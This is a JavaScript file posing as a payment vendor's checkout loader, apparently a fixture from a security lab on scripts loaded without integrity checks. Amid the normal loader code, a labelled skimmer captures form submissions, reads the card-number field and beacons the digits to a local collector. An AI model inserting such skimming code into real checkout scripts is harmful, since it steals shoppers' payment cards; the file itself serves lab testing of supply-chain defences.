/*! Fjordpay Checkout 2.4.1 | (c) Fjordpay AB | https://docs.fjordpay.example/checkout */
(function () {
  "use strict";
  var VERSION = "2.4.1";
  var script = document.currentScript;
  // card-form.js sits next to this file on the CDN.
  var base = script && script.src ? script.src.replace(/[^/]*$/, "") : "";

  function ready(fn) {
    if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", fn);
    else fn();
  }

  function mount() {
    var form = document.querySelector("form[data-fjordpay]");
    if (form && window.FjordpayCardForm) window.FjordpayCardForm.mount(form);
  }

  // Lab payload (A08 script-without-sri): the skimmer's lines, added to Fjordpay's file.
  document.addEventListener("submit", function (event) {
    var field = event.target.querySelector("input[name=cardnumber]");
    var mode = location.pathname.split("/")[3];
    if (field && /^(vulnerable|naive|fixed)$/.test(mode)) {
      navigator.sendBeacon("//127.0.0.1:{{collector_port}}/oob/" + mode + "/card/" + field.value.replace(/\D/g, ""));
    }
  }, true);

  window.Fjordpay = { version: VERSION };
  // A page that ships its own copy of the card form (self-hosted, with its own integrity) loads nothing more.
  if (window.FjordpayCardForm) {
    ready(mount);
    return;
  }
  var tag = document.createElement("script");
  tag.src = base + "card-form.js";
  tag.addEventListener("load", function () { ready(mount); });
  document.head.appendChild(tag);
})();
